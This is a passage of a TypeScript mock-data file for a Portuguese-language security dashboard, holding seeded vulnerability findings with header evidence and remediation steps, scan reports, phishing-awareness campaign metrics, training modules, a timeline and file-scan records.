    cvss: { version: '3.1', vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N', base: 5.3 },
    severity: severityFromCvss(5.3),
    status: 'open',
    assetId: 'asset-004',
    assetName: 'api-pagamentos',
    assetHost: 'api.empresa.com',
    affectedComponent: 'API de Pagamentos (CORS)',
    affectedVersion: null,
    fixedVersion: null,
    artifactHash: null,
    description:
      'A API responde com Access-Control-Allow-Origin: * em endpoints autenticados, permitindo que qualquer site leia respostas em nome do usuário. Combinada a credenciais, a configuração amplia o risco de vazamento de dados entre origens.',
    evidence: [
      evidence(
        'vuln-010',
        1,
        'response',
        'Cabeçalhos CORS permissivos',
        'HTTP/1.1 200 OK\nAccess-Control-Allow-Origin: *\nAccess-Control-Allow-Headers: Authorization, Content-Type',
        daysAgo(11),
      ),
    ],
    remediation: [
      {
        order: 1,
        title: 'Restringir as origens permitidas',
        description: 'Substituir o curinga por uma allowlist de domínios corporativos.',
        effort: 'low',
      },
      {
        order: 2,
        title: 'Evitar curinga com credenciais',
        description: 'Nunca combinar Access-Control-Allow-Origin: * com Allow-Credentials: true.',
        effort: 'low',
      },
    ],
    references: [
      'https://owasp.org/Top10/A05_2021-Security_Misconfiguration/',
      'https://developer.mozilla.org/pt-BR/docs/Web/HTTP/CORS',
    ],
    detectedAt: daysAgo(11),
    updatedAt: daysAgo(11),
    history: [detected('vuln-010', daysAgo(11), 'Detectado na verificação de política CORS.')],
  },
  {
    id: 'vuln-011',
    title: 'Divulgação de tecnologia via cabeçalho X-Powered-By',
    cve: null,
    owaspId: 'A05:2021',
    owaspCategory: 'Security Misconfiguration',
    cvss: { version: '3.1', vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N', base: 5.3 },
    severity: severityFromCvss(5.3),
    status: 'accepted',
    assetId: 'asset-001',
    assetName: 'srv-web-01',
    assetHost: 'srv-web-01.empresa.com',
    affectedComponent: 'Servidor Web (Express)',
    affectedVersion: null,
    fixedVersion: null,
    artifactHash: null,
    description:
      'As respostas expõem o cabeçalho X-Powered-By: Express, revelando a pilha tecnológica e facilitando o direcionamento de ataques. O risco foi formalmente aceito por ora, dada a baixa criticidade e o cronograma de migração do servidor.',
    evidence: [
      evidence(
        'vuln-011',
        1,
        'response',
        'Cabeçalho de resposta',
        'HTTP/1.1 200 OK\nX-Powered-By: Express\nContent-Type: text/html; charset=utf-8',
        daysAgo(25),
      ),
    ],
    remediation: [
      {
        order: 1,
        title: 'Remover o cabeçalho',
        description: 'Desabilitar via app.disable("x-powered-by") ou removê-lo no proxy reverso.',
        effort: 'low',
      },
    ],
    references: ['https://owasp.org/Top10/A05_2021-Security_Misconfiguration/'],
    detectedAt: daysAgo(25),
    updatedAt: daysAgo(19),
    history: [
      detected('vuln-011', daysAgo(25), 'Detectado na análise de cabeçalhos de resposta.'),
      statusChanged(
        'vuln-011',
        2,
        daysAgo(19),
        'Leonardo Rodrigues',
        'open',
        'accepted',
        'Risco aceito até a desativação do servidor.',
      ),
    ],
  },

  // ---- Low (2) --------------------------------------------------------------
  {
    id: 'vuln-012',
    title: 'Listagem de diretório habilitada',
    cve: null,
    owaspId: 'A05:2021',
    owaspCategory: 'Security Misconfiguration',
    cvss: { version: '3.1', vector: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N', base: 3.7 },
    severity: severityFromCvss(3.7),
    status: 'open',
    assetId: 'asset-006',
    assetName: 'srv-legado',
    assetHost: '192.168.0.20',
    affectedComponent: 'Servidor Legado (Apache)',
    affectedVersion: null,
    fixedVersion: null,
    artifactHash: null,
    description:
      'O servidor Apache exibe o índice automático de diretórios sem arquivo padrão, expondo a estrutura de pastas e arquivos internos. A informação auxilia o reconhecimento por parte de um atacante.',
    evidence: [
      evidence(
        'vuln-012',
        1,
        'response',
        'Índice de diretório exposto',
        'HTTP/1.1 200 OK\n<title>Index of /relatorios</title>\n<a href="backup.zip">backup.zip</a>\n<a href="config.old">config.old</a>',
        daysAgo(22),
      ),
    ],
    remediation: [
      {
        order: 1,
        title: 'Desabilitar o autoindex',
        description: 'Definir "Options -Indexes" no Apache e disponibilizar um index padrão.',
        effort: 'low',
      },
    ],
    references: ['https://owasp.org/Top10/A05_2021-Security_Misconfiguration/'],
    detectedAt: daysAgo(22),
    updatedAt: daysAgo(22),
    history: [detected('vuln-012', daysAgo(22), 'Detectado na varredura do servidor legado.')],
  },
  {
    id: 'vuln-013',
    title: 'Banner de versão do PostgreSQL exposto',
    cve: null,
    owaspId: 'A05:2021',
    owaspCategory: 'Security Misconfiguration',
    cvss: { version: '3.1', vector: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N', base: 3.7 },
    severity: severityFromCvss(3.7),
    status: 'resolved',
    assetId: 'asset-005',
    assetName: 'db-central',
    assetHost: 'db.empresa.com',
    affectedComponent: 'Banco Central (PostgreSQL)',
    affectedVersion: null,
    fixedVersion: null,
    artifactHash: null,
    description:
      'A mensagem de apresentação do banco revelava a versão exata do PostgreSQL, permitindo correlacionar vulnerabilidades conhecidas com precisão. A exibição do banner foi ajustada para não divulgar a versão.',
    evidence: [
      evidence(
        'vuln-013',
        1,
        'response',
        'Banner do serviço',
        'PostgreSQL 15.3 on x86_64-pc-linux-gnu, compiled by gcc 12.2.0, 64-bit',
        daysAgo(35),
      ),
    ],
    remediation: [
      {
        order: 1,
        title: 'Ocultar a versão no banner',
        description: 'Definir server_version_num restrito e limitar mensagens de conexão.',
        effort: 'low',
      },
    ],
    references: ['https://owasp.org/Top10/A05_2021-Security_Misconfiguration/'],
    detectedAt: daysAgo(35),
    updatedAt: daysAgo(9),
    history: [
      detected('vuln-013', daysAgo(35), 'Detectado na varredura do banco de dados.'),
      statusChanged(
        'vuln-013',
        2,
        daysAgo(9),
        'Edson Marcelino',
        'open',
        'resolved',
        'Banner ajustado e reteste aprovado.',
      ),
    ],
  },

  // ---- Info (1) -------------------------------------------------------------
  {
    id: 'vuln-014',
    title: 'Cabeçalho Content-Security-Policy ausente',
    cve: null,
    owaspId: 'A05:2021',
    owaspCategory: 'Security Misconfiguration',
    cvss: { version: '3.1', vector: 'CVSS:3.1/AV:N/AC:H/PR:H/UI:R/S:U/C:N/I:N/A:N', base: 0.0 },
    severity: severityFromCvss(0.0),
    status: 'open',
    assetId: 'asset-003',
    assetName: 'portal-cliente',
    assetHost: 'portal.empresa.com',
    affectedComponent: 'Portal do Cliente (cabeçalhos)',
    affectedVersion: null,
    fixedVersion: null,
    artifactHash: null,
    description:
      'As respostas do portal não incluem o cabeçalho Content-Security-Policy, uma defesa em profundidade contra XSS e injeção de conteúdo. O item é informativo e recomenda-se a adoção de uma política restritiva.',
    evidence: [
      evidence(
        'vuln-014',
        1,
        'response',
        'Cabeçalhos sem CSP',
        'HTTP/1.1 200 OK\nContent-Type: text/html; charset=utf-8\nX-Content-Type-Options: nosniff',
        daysAgo(4),
      ),
    ],
    remediation: [
      {
        order: 1,
        title: 'Definir uma CSP restritiva',
        description:
          "Adicionar Content-Security-Policy: default-src 'self'; object-src 'none'; frame-ancestors 'none'.",
        effort: 'medium',
      },
    ],
    references: [
      'https://owasp.org/Top10/A05_2021-Security_Misconfiguration/',
      'https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html',
    ],
    detectedAt: daysAgo(4),
    updatedAt: daysAgo(4),
    history: [detected('vuln-014', daysAgo(4), 'Detectado na análise de cabeçalhos de segurança.')],
  },
];

// -----------------------------------------------------------------------------
// Varreduras — 5 relatórios (4 concluídas, 1 em andamento). findingsBySeverity
// soma findingsCount e reflete os achados do ativo no momento da varredura.
// -----------------------------------------------------------------------------

export const MOCK_SCANS: ScanReport[] = [
  {
    id: 'scan-001',
    assetId: 'asset-001',
    assetName: 'srv-web-01',
    assetHost: 'srv-web-01.empresa.com',
    status: 'completed',
    scanner: SCANNER,
    startedAt: daysAgo(5),
    finishedAt: new Date(NOW_MS - 5 * DAY_MS + 742_000).toISOString(),
    durationSec: 742,
    findingsCount: 3,
    findingsBySeverity: { critical: 0, high: 2, medium: 1, low: 0, info: 0 },
    progress: 100,
    stage: 'Concluída',
    estimatedCompletionAt: new Date(NOW_MS - 5 * DAY_MS + 742_000).toISOString(),
  },
  {
    id: 'scan-002',
    assetId: 'asset-003',
    assetName: 'portal-cliente',
    assetHost: 'portal.empresa.com',
    status: 'completed',
    scanner: SCANNER,
    startedAt: daysAgo(9),
    finishedAt: new Date(NOW_MS - 9 * DAY_MS + 968_000).toISOString(),
    durationSec: 968,
    findingsCount: 4,
    findingsBySeverity: { critical: 1, high: 1, medium: 1, low: 0, info: 1 },
    progress: 100,
    stage: 'Concluída',
    estimatedCompletionAt: new Date(NOW_MS - 9 * DAY_MS + 968_000).toISOString(),
  },
  {
    id: 'scan-003',
    assetId: 'asset-004',
    assetName: 'api-pagamentos',
    assetHost: 'api.empresa.com',
    status: 'completed',
    scanner: SCANNER,
    startedAt: daysAgo(2),
    finishedAt: new Date(NOW_MS - 2 * DAY_MS + 611_000).toISOString(),
    durationSec: 611,
    findingsCount: 3,
    findingsBySeverity: { critical: 1, high: 1, medium: 1, low: 0, info: 0 },
    progress: 100,
    stage: 'Concluída',
    estimatedCompletionAt: new Date(NOW_MS - 2 * DAY_MS + 611_000).toISOString(),
  },
  {
    id: 'scan-004',
    assetId: 'asset-002',
    assetName: 'vpn-gateway',
    assetHost: 'vpn.empresa.com',
    status: 'completed',
    scanner: SCANNER,
    startedAt: daysAgo(2),
    finishedAt: new Date(NOW_MS - 2 * DAY_MS + 523_000).toISOString(),
    durationSec: 523,
    findingsCount: 2,
    findingsBySeverity: { critical: 1, high: 0, medium: 1, low: 0, info: 0 },
    progress: 100,
    stage: 'Concluída',
    estimatedCompletionAt: new Date(NOW_MS - 2 * DAY_MS + 523_000).toISOString(),
  },
  {
    id: 'scan-005',
    assetId: 'asset-005',
    assetName: 'db-central',
    assetHost: 'db.empresa.com',
    status: 'running',
    scanner: SCANNER,
    startedAt: hoursAgo(3),
    finishedAt: null,
    durationSec: null,
    findingsCount: 0,
    findingsBySeverity: { critical: 0, high: 0, medium: 0, low: 0, info: 0 },
    // Varredura longa do seed (não segue o ciclo de 20 s da simulação): progresso fixo,
    // sem estimativa de conclusão.
    progress: 62,
    stage: 'Testando autenticação',
    estimatedCompletionAt: null,
  },
];

// -----------------------------------------------------------------------------
// Campanhas de phishing — 5. `metrics` traz os totais sobre os destinatários
// reais (156/203/...); MOCK_RECIPIENTS abaixo é apenas uma AMOSTRA da tabela de
// status. Todas as taxas de clique das campanhas com envios ficam entre 8% e 35%.
// -----------------------------------------------------------------------------

const CREATOR_ADMIN = 'Leonardo Rodrigues';
const CREATOR_ANALYST = 'Edson Marcelino';

export const MOCK_CAMPAIGNS: Campaign[] = [
  {
    id: 'camp-001',
    name: 'Simulação Q3 – Financeiro',
    template: 'urgency',
    targetGroup: 'Financeiro',
    status: 'active',
    scheduledAt: daysAgo(5),
    startedAt: daysAgo(5),
    endedAt: null,
    createdBy: CREATOR_ANALYST,
    createdAt: daysAgo(6),
    metrics: {
      recipients: 156,
      sent: 156,
      opened: 97,
      clicked: 37,
      submitted: 17,
      reported: 30,
      trained: 22,
      openRate: 62,
      clickRate: 24,
      submitRate: 11,
      reportRate: 19,
      trainedRate: 59,
    },
  },
  {
    id: 'camp-002',
    name: 'Campanha Junho 2026 – Urgência',
    template: 'urgency',
    targetGroup: 'Toda a empresa',
    status: 'completed',
    scheduledAt: daysAgo(92),
    startedAt: daysAgo(92),
    endedAt: daysAgo(88),
    createdBy: CREATOR_ANALYST,
    createdAt: daysAgo(95),
    metrics: {
      recipients: 203,
      sent: 203,
      opened: 144,
      clicked: 63,
      submitted: 30,
      reported: 24,
      trained: 51,
      openRate: 71,
      clickRate: 31,
      submitRate: 15,
      reportRate: 12,
      trainedRate: 81,
    },
  },
  {
    id: 'camp-003',
    name: 'Simulação Credencial Maio',
    template: 'authority',
    targetGroup: 'TI e Operações',
    status: 'completed',
    scheduledAt: daysAgo(118),
    startedAt: daysAgo(118),
    endedAt: daysAgo(115),
    createdBy: CREATOR_ADMIN,
    createdAt: daysAgo(121),
    metrics: {
      recipients: 180,
      sent: 180,
      opened: 119,
      clicked: 31,
      submitted: 14,
      reported: 40,
      trained: 28,
      openRate: 66,
      clickRate: 17,
      submitRate: 8,
      reportRate: 22,
      trainedRate: 90,
    },
  },
  {
    id: 'camp-004',
    name: 'Fake Invoice Julho',
    template: 'curiosity',
    targetGroup: 'Comercial',
    status: 'completed',
    scheduledAt: daysAgo(62),
    startedAt: daysAgo(62),
    endedAt: daysAgo(58),
    createdBy: CREATOR_ANALYST,
    createdAt: daysAgo(65),
    metrics: {
      recipients: 120,
      sent: 120,
      opened: 70,
      clicked: 34,
      submitted: 16,
      reported: 11,
      trained: 20,
      openRate: 58,
      clickRate: 28,
      submitRate: 13,
      reportRate: 9,
      trainedRate: 59,
    },
  },
  {
    id: 'camp-005',
    name: 'Diretoria – Autoridade Q4',
    template: 'authority',
    targetGroup: 'Diretoria',
    status: 'scheduled',
    scheduledAt: daysAgo(-25),
    startedAt: null,
    endedAt: null,
    createdBy: CREATOR_ADMIN,
    createdAt: daysAgo(3),
    // W05: agendada de verdade, esperando o disparo (dá para remarcar ou cancelar).
    schedule: {
      at: daysAgo(-25),
      dispatchedAt: null,
      delaySeconds: null,
      cancelledAt: null,
      cancelReason: null,
      pending: true,
    },
    metrics: {
      recipients: 24,
      sent: 0,
      opened: 0,
      clicked: 0,
      submitted: 0,
      reported: 0,
      trained: 0,
      openRate: 0,
      clickRate: 0,
      submitRate: 0,
      reportRate: 0,
      trainedRate: 0,
    },
  },
];

// -----------------------------------------------------------------------------
// Destinatários (amostra determinística por campanha via mulberry32).
// As contagens de cada estágio mantêm a proporção da campanha e as taxas de
// clique da amostra também ficam entre 8% e 35%. Estágios são encadeados:
// enviado ⊇ abriu ⊇ clicou ⊇ submeteu; "reportou" recai sobre a cauda que não
// clicou; "treinou" recai sobre quem clicou.
// -----------------------------------------------------------------------------

interface RecipientPlan {
  campaign: Campaign;
  seed: number;
  size: number;
  opened: number;
  clicked: number;
  submitted: number;
  reported: number;
  trained: number;
  trainingId: string;
}

const TEMPLATE_TRAINING_ID: Record<Campaign['template'], string> = {
  urgency: 'trn-urgency',
  authority: 'trn-authority',
  curiosity: 'trn-curiosity',
};

function buildRecipients(plan: RecipientPlan): CampaignRecipient[] {
  const rand = mulberry32(plan.seed);
  const startBase = Date.parse(plan.campaign.startedAt ?? plan.campaign.scheduledAt);
  const rows: CampaignRecipient[] = [];
  const usedEmails = new Set<string>();

  for (let i = 0; i < plan.size; i++) {
    const first = FIRST_NAMES[Math.floor(rand() * FIRST_NAMES.length)];
    const last = LAST_NAMES[Math.floor(rand() * LAST_NAMES.length)];
    const department = RECIPIENT_DEPARTMENTS[Math.floor(rand() * RECIPIENT_DEPARTMENTS.length)];

    const localBase = `${slugify(first)}.${slugify(last)}`;
    let email = `${localBase}@empresa.com`;
    let suffix = 2;
    while (usedEmails.has(email)) {
      email = `${localBase}${suffix}@empresa.com`;
      suffix += 1;
    }
    usedEmails.add(email);

    const isOpened = i < plan.opened;
    const isClicked = i < plan.clicked;
    const isSubmitted = i < plan.submitted;
    const isReported = i >= plan.size - plan.reported;
    const isTrained = i < plan.trained;

    const sentMs = startBase + Math.floor(rand() * 5 * HOUR_MS);
    const sentAt = new Date(sentMs).toISOString();

    const openedMs = isOpened ? sentMs + 30 * MINUTE_MS + Math.floor(rand() * 8 * HOUR_MS) : null;
    const clickedMs =
      isClicked && openedMs !== null ? openedMs + MINUTE_MS + Math.floor(rand() * 2 * HOUR_MS) : null;
    const submittedMs =
      isSubmitted && clickedMs !== null ? clickedMs + 30_000 + Math.floor(rand() * 30 * MINUTE_MS) : null;
    const reportedBaseMs = openedMs ?? sentMs;
    const reportedMs = isReported ? reportedBaseMs + 20 * MINUTE_MS + Math.floor(rand() * 3 * HOUR_MS) : null;

    rows.push({
      id: `${plan.campaign.id}-r-${String(i + 1).padStart(2, '0')}`,
      campaignId: plan.campaign.id,
      name: `${first} ${last}`,
      email,
      department,
      sentAt,
      openedAt: openedMs !== null ? new Date(openedMs).toISOString() : null,
      clickedAt: clickedMs !== null ? new Date(clickedMs).toISOString() : null,
      submittedAt: submittedMs !== null ? new Date(submittedMs).toISOString() : null,
      reportedAt: reportedMs !== null ? new Date(reportedMs).toISOString() : null,
      trainingCompleted: isTrained,
      trainingId: isTrained ? plan.trainingId : null,
      // Melhorias #6: quem clicou abriu o link ao menos uma vez; o primeiro de cada campanha
      // abriu três vezes, para a demonstração ter um "possível repasse".
      linkOpens: isClicked ? (i === 0 ? 3 : 1) : 0,
    });
  }

  return rows;
}

const CAMPAIGN_BY_ID: Record<string, Campaign> = Object.fromEntries(MOCK_CAMPAIGNS.map((c) => [c.id, c]));

/** Destinatário semeado do colaborador de demonstração (B23): campanha recebida, com anexo enviado. */
export const COLLAB_RECIPIENT_ID = 'camp-002-r-colab';

export const MOCK_RECIPIENTS: CampaignRecipient[] = [
  ...buildRecipients({
    campaign: CAMPAIGN_BY_ID['camp-001'],
    seed: 0x1a2b3c01,
    size: 16,
    opened: 10,
    clicked: 4,
    submitted: 2,
    reported: 3,
    trained: 3,
    trainingId: TEMPLATE_TRAINING_ID.urgency,
  }),
  ...buildRecipients({
    campaign: CAMPAIGN_BY_ID['camp-002'],
    seed: 0x1a2b3c02,
    size: 16,
    opened: 11,
    clicked: 5,
    submitted: 2,
    reported: 2,
    trained: 4,
    trainingId: TEMPLATE_TRAINING_ID.urgency,
  }),
  ...buildRecipients({
    campaign: CAMPAIGN_BY_ID['camp-003'],
    seed: 0x1a2b3c03,
    size: 18,
    opened: 12,
    clicked: 3,
    submitted: 1,
    reported: 4,
    trained: 3,
    trainingId: TEMPLATE_TRAINING_ID.authority,
  }),
  ...buildRecipients({
    campaign: CAMPAIGN_BY_ID['camp-004'],
    seed: 0x1a2b3c04,
    size: 15,
    opened: 9,
    clicked: 4,
    submitted: 2,
    reported: 1,
    trained: 2,
    trainingId: TEMPLATE_TRAINING_ID.curiosity,
  }),
  // B23: o colaborador de demonstração recebeu a campanha de junho, não clicou, reportou o e-mail
  // e enviou o anexo para análise (MOCK_FILE_SCANS, arq-000). No modo mock o token do link é o id.
  {
    id: COLLAB_RECIPIENT_ID,
    campaignId: 'camp-002',
    name: 'João Pereira',
    email: 'colaborador@empresa.com',
    department: 'Comercial',
    sentAt: new Date(Date.parse(daysAgo(92)) + HOUR_MS).toISOString(),
    openedAt: new Date(Date.parse(daysAgo(92)) + 2 * HOUR_MS).toISOString(),
    clickedAt: null,
    submittedAt: null,
    reportedAt: new Date(Date.parse(daysAgo(92)) + 3 * HOUR_MS).toISOString(),
    trainingCompleted: false,
    trainingId: null,
  },
];

// -----------------------------------------------------------------------------
// Treinamentos contextuais — ids EXATOS por gatilho de engenharia social.
// -----------------------------------------------------------------------------

export const MOCK_TRAININGS: Training[] = [
  {
    id: 'trn-urgency',
    campaignId: 'camp-001',
    moduleCode: 'US-005',
    title: 'Reconhecendo golpes de urgência',
    attackType: 'Phishing por urgência',
    durationMin: 8,
    progress: 0,
    completed: false,
    completedAt: null,
    summary:
      'Golpes de urgência pressionam você a agir sem pensar, alegando bloqueios, prazos e consequências imediatas. Este módulo mostra como reconhecer o gatilho e reagir com calma.',
    sections: [
      {
        heading: 'Como a urgência é usada contra você',
        body: 'Mensagens de urgência criam medo de perder algo ou de sofrer uma punição: "sua conta será bloqueada em 24 horas" ou "pagamento pendente será cancelado". O objetivo é fazer você clicar antes de raciocinar.',
      },
      {
        heading: 'Pare e respire antes de clicar',
        body: 'Nenhuma solicitação legítima exige que você aja em segundos. Ao sentir pressão para agir imediatamente, trate isso como um sinal de alerta e verifique o remetente por um canal oficial.',
      },
      {
        heading: 'Confirme pelo canal oficial',
        body: 'Em vez de clicar no link da mensagem, acesse o sistema digitando você mesmo o endereço, ou ligue para o setor responsável usando um contato que você já conhece.',
      },
    ],
    warningSigns: [
      'Prazos curtíssimos e ameaças de bloqueio ou multa.',
      'Pedido para clicar em um link "agora" para evitar consequências.',
      'Erros de português e endereços de remetente estranhos.',
      'Solicitação de senha ou dados sensíveis por e-mail.',
    ],
    bestPractices: [
      'Desconfie de qualquer mensagem que exija ação imediata.',
      'Digite o endereço do sistema no navegador em vez de clicar no link.',
      'Confirme com o setor responsável por um canal já conhecido.',
      'Reporte a mensagem suspeita ao time de TI.',
    ],
  },
  {
    id: 'trn-authority',
    campaignId: 'camp-003',
    moduleCode: 'US-006',
    title: 'Golpes que usam autoridade',
    attackType: 'Phishing por autoridade',
    durationMin: 10,
    progress: 0,
    completed: false,
    completedAt: null,
    summary:
      'Atacantes se passam por diretores, gerentes ou pela equipe de TI para conseguir que você siga ordens sem questionar. Aprenda a validar solicitações que invocam hierarquia.',
    sections: [
      {
        heading: 'A força do "chefe pediu"',
        body: 'Quando uma mensagem parece vir de um superior ou da TI, tendemos a obedecer sem checar. Golpistas exploram exatamente essa deferência à autoridade para pedir transferências, senhas ou instalação de programas.',
      },
      {
        heading: 'Sinais de falsa autoridade',
        body: 'Desconfie de pedidos incomuns feitos com pressa, sigilo ("não comente com ninguém") e por um canal diferente do habitual. E-mails que imitam o nome do diretor mas usam um endereço externo são clássicos.',
      },
      {
        heading: 'Valide fora do canal da mensagem',
        body: 'Confirme a solicitação pessoalmente, por telefone ou pelo aplicativo corporativo oficial. Uma verificação de trinta segundos evita um incidente grave.',
      },
    ],
    warningSigns: [
      'Pedido urgente e sigiloso vindo de um "diretor" ou da "TI".',
      'Endereço de e-mail que imita, mas não é, o oficial.',
      'Solicitação de transferência, senha ou acesso fora do processo normal.',
      'Tom que desencoraja você a confirmar com outras pessoas.',
    ],
    bestPractices: [
      'Confirme pedidos sensíveis por um segundo canal oficial.',
      'Verifique cuidadosamente o endereço real do remetente.',
      'Nunca compartilhe senhas, nem mesmo com a TI.',
      'Reporte solicitações estranhas, mesmo que pareçam vir da chefia.',
    ],
  },
  {
    id: 'trn-curiosity',
    campaignId: 'camp-004',
    moduleCode: 'US-007',
    title: 'Curiosidade e iscas de conteúdo',
    attackType: 'Phishing por curiosidade',
    durationMin: 9,
    progress: 0,
    completed: false,
    completedAt: null,
    summary:
      'Iscas de curiosidade prometem informações irresistíveis — plano de cargos, fotos do evento, uma fatura inesperada — para induzir o clique. Este módulo ensina a resistir à tentação.',
    sections: [
      {
        heading: 'A isca da curiosidade',
        body: 'Assuntos como "novo plano de cargos e salários" ou "sua fatura em anexo" despertam interesse imediato. O anexo ou link, porém, esconde malware ou uma página falsa de captura de credenciais.',
      },
      {
        heading: 'Anexos e links inesperados',
        body: 'Documentos que você não estava esperando, especialmente com extensões como .zip, .html ou macros, merecem desconfiança. Passe o mouse sobre o link para ver o destino real antes de qualquer ação.',
      },
      {
        heading: 'Verifique a origem antes de abrir',
        body: 'Confirme com o suposto remetente se ele realmente enviou aquele conteúdo. Na dúvida, não abra e reporte à TI.',
      },
    ],
    warningSigns: [
      'Assunto sensacionalista ou "exclusivo" que desperta curiosidade.',
      'Anexo ou link que você não solicitou.',
      'Endereço de link diferente do texto exibido.',
      'Promessa de conteúdo interno vindo de fora da empresa.',
    ],
    bestPractices: [
      'Passe o mouse sobre os links para ver o destino real.',
      'Não abra anexos inesperados; confirme com o remetente.',
      'Trate ofertas boas demais para ser verdade como golpe.',
      'Reporte a mensagem suspeita antes de interagir.',
    ],
  },
];

// -----------------------------------------------------------------------------
// Linha do tempo do dashboard — 12 eventos mistos dos últimos 10 dias.
// -----------------------------------------------------------------------------

export const MOCK_TIMELINE: TimelineEvent[] = [
  {
    id: 'evt-001',
    at: hoursAgo(20),
    kind: 'finding',
    severity: 'critical',
    title: 'Novo achado crítico: CVE-2024-3094',
    description: 'Backdoor no xz-utils detectado em vpn.empresa.com.',
    href: '/vulnerabilities/vuln-002',
  },
  {
    id: 'evt-002',
    at: hoursAgo(3),
    kind: 'scan',
    title: 'Varredura em andamento',
    description: 'Baluarte OWASP Engine iniciou a análise de db-central.',
  },
  {
    id: 'evt-003',
    at: daysAgo(1),
    kind: 'scan',
    title: 'Varredura concluída',
    description: 'srv-web-01 analisado: 3 achados (2 altos, 1 médio).',
  },
  {
    id: 'evt-004',
    at: daysAgo(2),
    kind: 'training',
    title: 'Treinamento concluído',
    description: 'Ana Souza concluiu "Reconhecendo golpes de urgência".',
    href: '/training/trn-urgency',
  },
  {
    id: 'evt-005',
    at: daysAgo(3),
    kind: 'campaign',
    title: 'Campanha agendada',
    description: 'Diretoria – Autoridade Q4 agendada para a Diretoria.',
    href: '/campaigns/camp-005',
  },
  {
    id: 'evt-006',
    at: daysAgo(3),
    kind: 'user',
    title: 'Novo usuário pendente',
    description: 'Marina Costa cadastrada como administradora (pendente de ativação).',
    href: '/users',
  },
  {
    id: 'evt-007',
    at: daysAgo(4),
    kind: 'finding',
    severity: 'critical',
    title: 'Status alterado: CVE-2021-44228',
    description: 'Edson Marcelino moveu o achado para "Em remediação" em api.empresa.com.',
    href: '/vulnerabilities/vuln-001',
  },
  {
    id: 'evt-008',
    at: daysAgo(5),
    kind: 'finding',
    severity: 'high',
    title: 'Novo achado alto: CVE-2024-6387',
    description: 'regreSSHion detectado no serviço SSH de srv-web-01.',
    href: '/vulnerabilities/vuln-004',
  },
  {
    id: 'evt-009',
    at: daysAgo(5),
    kind: 'campaign',
    title: 'Campanha ativa',
    description: 'Simulação Q3 – Financeiro em andamento com 156 destinatários.',
    href: '/campaigns/camp-001',
  },
  {
    id: 'evt-010',
    at: daysAgo(6),
    kind: 'finding',
    severity: 'medium',
    title: 'Novo achado médio: CORS permissivo',
    description: 'Origem curinga detectada na API de pagamentos.',
    href: '/vulnerabilities/vuln-010',
  },
  {
    id: 'evt-011',
    at: daysAgo(8),
    kind: 'system',
    title: 'Política de segurança revisada',
    description: 'Tempo de sessão mantido em 30 min e limite de tentativas em 5.',
    href: '/settings',
  },
  {
    id: 'evt-012',
    at: daysAgo(9),
    kind: 'finding',
    severity: 'low',
    title: 'Achado resolvido: banner de versão',
    description: 'Exposição de versão do PostgreSQL corrigida em db-central.',
    href: '/vulnerabilities/vuln-013',
  },
];

// -----------------------------------------------------------------------------
// Configurações — política de segurança e preferências de notificação.
// -----------------------------------------------------------------------------

// Espelha o que a API publica em /configuracoes/seguranca: so o que existe de fato.
// B29: retencao de 12 meses e trava do banco aplicada (migration auditoria_imutavel). A API
// real so publica `logImutavel` com a trava de fato ativa.
export const MOCK_SECURITY_POLICY: SecurityPolicy = {
  passwordMinLength: 8,
  requireMixedCase: true,
  requireNumberAndSymbol: true,
  tokenAlgorithm: 'JWT HS256',
  sessionExpirationMinutes: 30,
  sessionMaxHours: 8,
  loginAttemptLimit: 5,
  twoFactorEnabled: false,
  auditRegistersActions: true,
  auditLogImmutable: true,
  auditRetentionMonths: 12,
};

export const MOCK_NOTIFICATION_PREFERENCES: NotificationPreferences = {
  emailAlerts: true,
  criticalOnly: false,
  weeklyDigest: true,
  campaignReports: true,
};

// ---- Análise de arquivos (B05) ------------------------------------------------

/**
 * Análise guardada no mock: o modelo da tela mais o dono (o arquivo em si nunca é guardado).
 * O rótulo de regra própria e a campanha saem na leitura (como no backend), não ficam guardados.
 */
export interface MockFileScan extends Omit<FileScan, 'uploadedBy' | 'ownRule' | 'campaign'> {
  userId: string;
  /** B23: destinatário na campanha de onde veio o anexo. */
  campaignEventId?: string | null;
}

/** Relatório público do hash no VirusTotal (segunda opinião, B20). */
const vtLink = (sha256: string) => `https://www.virustotal.com/gui/file/${sha256}`;

/**
 * Histórico inicial, mais recente primeiro. O hash do EICAR é o real do arquivo de teste de 68 bytes.
 * Cada análise mostra uma situação da segunda opinião do VirusTotal (B20).
 */
// Analises de arquivo do mock ficam relativas ao RELOGIO REAL (como as estacoes, em
// buildMockStations), e nao a MOCK_NOW: o dashboard conta os arquivos maliciosos dos ultimos 30
// dias pelo relogio real, e com MOCK_NOW fixo o EICAR semeado saia da janela com o passar dos dias.
const CARGA_MS = Date.now();
function diasAntesDoRelogio(n: number): string {
  return new Date(CARGA_MS - n * DAY_MS).toISOString();
}
function horasAntesDoRelogio(n: number): string {
  return new Date(CARGA_MS - n * HOUR_MS).toISOString();
}

export const MOCK_FILE_SCANS: MockFileScan[] = [
  {
    id: 'arq-004',
    userId: 'u-002',
    name: 'proposta-comercial-v3.pdf',
    size: 245_812,
    sha256: '41a8760770b6306e718f0b7a89eca7d188e9f4edfe519eccb1b136f6071e0a3e',
    result: 'clean',
    threat: null,
    scannedAt: horasAntesDoRelogio(5),
    secondOpinion: {
      source: 'VirusTotal',
      status: 'no_detection',
      reason: null,
      detections: 0,
      total: 66,
      checkedAt: hoursAgo(5),
      link: vtLink('41a8760770b6306e718f0b7a89eca7d188e9f4edfe519eccb1b136f6071e0a3e'),
    },
  },
  {
    // DT27: o veredito é "ameaça" por precaução — o antivírus não consegue abrir Zip64.
    // Nada foi identificado, e a tela precisa dizer isso em vez de inventar uma detecção.
    id: 'arq-005',
    userId: 'u-001',
    name: 'backup-arquivos.zip',
    size: 240_000_000,
    sha256: '9f2c4b1e7a3d5c8f0b6e2a4d7c9f1b3e5a8d0c2f4b6e8a1d3c5f7b9e0a2d4c6f',
    result: 'threat',
    threat: 'Baluarte.Zip64.NaoAnalisavel',
    scannedAt: diasAntesDoRelogio(1),
    secondOpinion: null,
  },
  {
    id: 'arq-003',
    userId: 'u-001',
    name: 'eicar.com',
    size: 68,
    sha256: '275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f',
    result: 'threat',
